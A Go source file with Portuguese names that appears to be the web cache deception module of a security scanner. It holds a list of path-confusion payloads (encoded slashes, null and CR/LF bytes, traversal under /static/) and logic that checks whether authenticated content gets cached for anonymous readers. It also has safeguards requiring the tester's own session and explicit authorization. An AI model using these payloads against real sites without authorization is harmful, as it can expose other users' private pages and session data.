package main

import (
	"context"
	"fmt"
	"net/url"
	"strings"
)

type variante struct {
	nome  string
	monta func(p string) string
	nota  string
}

var variantesDeception = []variante{
	{"sufixo-.css", func(p string) string { return p + ".css" }, "extensão colada no fim do caminho"},
	{"sufixo-.js", func(p string) string { return p + ".js" }, "idem, com .js"},
	{"sufixo-.avif", func(p string) string { return p + ".avif" }, "extensão nova, que regra antiga de borda costuma ignorar e regra nova aceita"},
	{"segmento-/x.css", func(p string) string { return p + "/x.css" }, "segmento a mais: PATH_INFO na origem, estático na borda"},
	{"segmento-/x.js", func(p string) string { return p + "/x.js" }, "idem, com .js"},
	{"barra-%2fx.css", func(p string) string { return p + "%2fx.css" }, "barra codificada: a borda decodifica e vê estático, a origem não"},
	{"cerquilha-%23x.css", func(p string) string { return p + "%23x.css" }, "fragmento codificado: quem decodifica corta em #, quem não decodifica vê .css"},
	{"interrogacao-%3fx.css", func(p string) string { return p + "%3fx.css" }, "query codificada: mesmo desacordo, com ?"},
	{"ponto-%2ex.css", func(p string) string { return p + "%2ex.css" }, "ponto codificado antes da extensão"},
	{"matriz-;x.css", func(p string) string { return p + ";x.css" }, "parâmetro de matriz: Java/Tomcat ignora, borda vê extensão"},
	{"duplabarra-//", func(p string) string { return "/" + strings.TrimPrefix(p, "/") + "/" }, "barra dupla/final: outra chave de cache, mesmo recurso"},
	{"prefixo-/%2e", func(p string) string { return "/%2e" + strings.TrimPrefix(p, "/") }, "prefixo com ponto codificado: caminho diferente, recurso igual"},
	{"nulo-%00x.css", func(p string) string { return p + "%00x.css" }, "null codificado: OpenLiteSpeed e alguns parsers truncam em %00, a borda vê .css"},
	{"lf-%0ax.css", func(p string) string { return p + "%0ax.css" }, "LF codificado: delimitador de rewrite do nginx; a borda vê .css"},
	{"cr-%0dx.css", func(p string) string { return p + "%0dx.css" }, "CR codificado: mesma discordância pelo %0d"},
	{"tab-%09x.css", func(p string) string { return p + "%09x.css" }, "tab codificado: corta em alguns parsers, a borda vê .css"},
	{"barrainv-%5cx.css", func(p string) string { return p + "%5cx.css" }, "barra invertida codificada: o IIS trata \\ como /, a borda não (Orange Tsai, confusion attacks)"},
	{"dir-estatico-..", func(p string) string { return "/static/..%2f" + strings.TrimPrefix(p, "/") }, "diretório estático + traversal: a origem resolve para o recurso dinâmico, a borda guarda sob a regra de /static/*"},
	{"exato-index.html", func(p string) string { return p + "%2f%2e%2e%2findex.html" }, "arquivo de match exato: a borda normaliza para /index.html (cacheável), a origem mantém o literal e serve o dinâmico"},
}

func caminhoVariante(u *url.URL, v variante) string {
	p := u.EscapedPath()
	if p == "" {
		p = "/"
	}
	p = strings.TrimSuffix(p, "/")
	if p == "" {
		p = "/"
	}
	return v.monta(p)
}

func urlVariante(base string, v variante, buster string) (string, error) {
	u, err := url.Parse(base)
	if err != nil {
		return "", err
	}
	novo := *u
	novo.Path = ""
	novo.RawPath = ""
	novo.RawQuery = ""
	novo.Fragment = ""
	cam := caminhoVariante(u, v)
	s := novo.String() + cam
	if u.RawQuery != "" {
		s += "?" + u.RawQuery + "&hcp=" + buster
	} else {
		s += "?hcp=" + buster
	}
	return s, nil
}

func (a *app) varrerDeception(ctx context.Context) {
	if a.o.cookie == "" || a.o.marca == "" {
		a.fatal("-mode deception exige -b <cookie da SUA sessão> E -marca <string que só aparece no seu conteúdo autenticado>.\n" +
			"       Sem a marca não há prova: \"a página foi cacheada\" não é vazamento — o achado é a SUA marca\n" +
			"       aparecendo numa resposta entregue a um cliente sem cookie nenhum.")
	}
	if a.cal.ModoBuster != "query" && !a.o.permitirChaveReal {
		a.fatal("a query não entra na chave deste cache, então o buster não isola a entrada da deception:\n" +
			"       cachear conteúdo autenticado numa URL que usuário real pede atingiria usuário real.\n" +
			"       Recusando. Se o programa autorizou por escrito, repita com -permitir-chave-real.")
	}
	if a.cal.ModoBuster != "query" && a.o.permitirChaveReal {
		a.riscoChaveReal("a query não entra na chave deste cache: o ?hcp= NÃO isola a entrada")
	}
	base := a.o.url
	a.prog(fmt.Sprintf("cache deception: %d variantes de caminho, marca de %d bytes", len(variantesDeception), len(a.o.marca)))
	for _, v := range variantesDeception {
		if ctx.Err() != nil || a.pararTudo {
			return
		}
		a.umaDeception(ctx, base, v)
	}
}

func (a *app) umaDeception(ctx context.Context, base string, v variante) {
	uAntes, err := urlVariante(base, v, a.novoBuster())
	if err != nil {
		a.aviso(v.nome + ": " + err.Error())
		return
	}
	antes, _, err := a.limpa(ctx, uAntes, a.o.pin, "antes")
	if err != nil {
		a.aviso(v.nome + ": foto do antes falhou: " + err.Error())
		return
	}
	b := a.novoBuster()
	u, err := urlVariante(base, v, b)
	if err != nil {
		a.aviso(v.nome + ": " + err.Error())
		return
	}
	if strings.Contains(string(antes.Corpo), a.o.marca) {
		a.aviso(v.nome + ": a marca já aparece SEM cookie antes de qualquer sonda — a página é pública, sonda descartada")
		return
	}
	auth, err := a.cli.fazer(ctx, sonda{Metodo: "GET", URL: u, Cookie: a.o.cookie, IP: a.o.pin})
	if err != nil {
		a.aviso(v.nome + ": requisição autenticada falhou: " + err.Error())
		return
	}
	autenticado := strings.Contains(string(auth.Corpo), a.o.marca)
	lAuth := lerEstado(auth.Hdr)
	cacheavel := lAuth.Presente && !temNoStore(lAuth.CC) && auth.Status == 200
	if lAuth.Estado == "hit" {
		cacheavel = true
	}

	vazou, reads, hits := false, 0, 0
	if autenticado {
		reads, hits, _ = a.lerLimpoMarca(ctx, u, a.o.marca)
		vazou = hits > 0
	}
	emit("deception", evt{"variante": v.nome, "url": u, "status": auth.Status,
		"autenticado": autenticado, "cacheavel": cacheavel, "vazou": vazou,
		"marca_len": len(a.o.marca), "reads": reads, "reads_hit": hits})

	cmds := []string{
		fmt.Sprintf("curl -s -b '<seu cookie>' '%s' -o /dev/null -D-   # a origem devolve SUA página", u),
		fmt.Sprintf("curl -s '%s' | grep -c '<sua marca>'              # sem cookie nenhum", u),
	}
	switch {
	case vazou:
		sev := "high"
		det := fmt.Sprintf("a variante %s (%s) foi buscada UMA vez com o cookie da minha sessão e a resposta ficou guardada: "+
			"%d de %d leituras SEM cookie nenhum devolveram a marca de %d bytes que só existe no meu conteúdo autenticado. "+
			"Conteúdo autenticado servido a anônimo. O buster ?hcp=%s mantém a entrada alcançável só por esta execução.",
			v.nome, v.nota, hits, reads, len(a.o.marca), b)
		if a.o.marcaSensivel {
			sev = "crit"
			det += " A marca foi declarada como PII/token (-marca-sensivel)."
		}
		a.finding("cache-deception", sev, "cache deception: conteúdo autenticado guardado na borda ("+v.nome+")", det, u, cmds)
	case autenticado && cacheavel:
		if a.o.verbose {
			a.prog(v.nome + ": a origem autenticou e a borda parece guardar, mas a leitura anônima não trouxe a marca")
		}
	case autenticado && !cacheavel:
		if a.o.verbose {
			a.prog(v.nome + ": a origem autenticou e a borda NÃO guardou (cacheavel=false) — sem vazamento")
		}
	default:
		if a.o.verbose {
			a.prog(fmt.Sprintf("%s: status %d, a origem não devolveu conteúdo autenticado nesta variante", v.nome, auth.Status))
		}
	}
}

func temNoStore(cc string) bool {
	l := strings.ToLower(cc)
	return strings.Contains(l, "no-store") || strings.Contains(l, "private")
}
